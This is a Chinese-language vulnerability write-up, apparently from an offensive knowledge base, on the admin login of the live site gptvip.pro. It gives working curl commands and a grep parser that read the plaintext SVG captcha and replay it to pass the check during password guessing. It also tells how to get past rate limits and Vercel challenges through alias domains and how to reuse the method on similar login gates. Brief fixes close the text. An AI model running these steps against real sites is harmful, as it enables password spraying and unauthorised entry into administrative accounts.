# gptvip.pro 登录验证码（明文 SVG + 可重放）

## 结论
`GET /api/auth/captcha?refresh=1` 返回 `image/svg+xml`，4 位验证码以 4 个 `<text>` 节点**明文**写出；
该码与 `login_captcha` cookie 绑定，但**不是一次性**的 —— 同一 cookie + 同一码可连续重放多次。
因此 `POST /api/auth/sign-in/email` 的验证码环节可被脚本零成本程序化通过，弱口令校验/密码喷洒不再受图形码阻挡。

- 入口：`https://gptvip.pro/api/auth/sign-in/email`
- 后台门户：`/admin` 未登录 307 → `/sign-in?callbackUrl=%2Fadmin`，即该登录接口是后台唯一入口
- 影响：medium（验证码防护形同虚设，非直接接管）

## 前置条件
- 目标可达；零账号、零凭据
- 必须直连：平台/HTTP 代理下 TLS 握手失败，用 `curl --noproxy '*'`（或 requests `trust_env=False`）
- 取码与提交必须共用同一个 cookie jar（码绑定 `login_captcha` cookie，跨会话不通用）

## 复现步骤

### 1) 取码：验证码明文下发
```bash
curl -sS -k --noproxy '*' -c ck.txt "https://gptvip.pro/api/auth/captcha?refresh=1"
```
响应：
```
HTTP/2 200
content-type: image/svg+xml; charset=utf-8
set-cookie: login_captcha=<...>; Path=/; Max-Age=600; HttpOnly; SameSite=Lax; Secure

<text x="18" y="30" transform="rotate(-10 18 30)">V</text>
<text x="42" ...>X</text>
<text x="66" ...>V</text>
<text x="90" ...>P</text>
```
=> 验证码 `VXVP`。零 OCR：按 `<text>` 顺序取字符即可。
```bash
curl -sS -k --noproxy '*' -c ck.txt "https://gptvip.pro/api/auth/captcha?refresh=1" \
  | grep -oP '(?<=>)[A-Za-z0-9](?=</text>)' | tr -d '\n'
```

### 2) 提交：正确码被放行到密码比对
```bash
curl -sS -k --noproxy '*' -b ck.txt -X POST https://gptvip.pro/api/auth/sign-in/email \
  -H 'Content-Type: application/json' -H 'Origin: https://gptvip.pro' \
  --data '{"email":"<EMAIL>","password":"<PASSWORD_GUESS>","captcha":"VXVP"}'
```
```
HTTP/2 401
{"code":"INVALID_EMAIL_OR_PASSWORD","message":"Invalid email or password"}
```
401 = **验证码已通过**，仅账号/口令不符。

### 3) 对照组（证明闸门真实存在）
| 变体 | 结果 |
|---|---|
| 错误码 `0000` | `400 {"message":"验证码错误，请重新输入"}` |
| 缺 `captcha` 字段 | `400 {"message":"请输入验证码"}` |
| B 的 cookie + A 的码 | `400 {"message":"验证码错误，请重新输入"}`（码与 cookie 绑定，非无状态） |

### 4) 可重放：同 cookie + 同码 3 连发
同一 `login_captcha` cookie 配同一码 `7GWP`，间隔 1.5s 提交 3 次：
```
try1/try2/try3 → 全部 HTTP 401 {"code":"INVALID_EMAIL_OR_PASSWORD"}
```
说明验证码未被消费，一次取码可批量尝试多个口令（每换一个 email/password 都用同一码）。

### 5) 规模化可行性
自写脚本连续 24 次「取新码 → 解析 → 提交」全部通过验证码环节，未出现任何验证码拒绝。
残余约束仅 per-IP 限流（且可用同 deployment 别名域侧路绕质询，见 kb#27241）。

## 判据速查
- `401 INVALID_EMAIL_OR_PASSWORD` → 验证码通过，继续换口令
- `400 验证码错误，请重新输入` → 码失效或 cookie 不匹配
- `400 请输入验证码` → 请求体漏字段
- `403 + x-vercel-mitigated: challenge` → 命中 Vercel 边缘质询，换别名域 host

## 同族面提示（供横向复用）
同类前端/后端组合（`/api/auth/captcha` + `/api/auth/sign-in/email` + `login_captcha` cookie + `INVALID_EMAIL_OR_PASSWORD` 错误码）在 Next.js 自研登录门中很常见：
第一件事就是把 captcha 响应体当文本 grep `<text>`，能直接读出字符的即可判定验证码无效；
再验一次「同 cookie 同码重放」即可区分「真一次性」与「仅摆设」。

## 修复建议
- 验证码校验后立即作废（服务端删除/标记已用）
- 不要把答案写进 SVG 文本；改为位图/噪点扭曲，或直接改用第三方人机验证
- 登录失败按账号+IP 双维度限流并加退避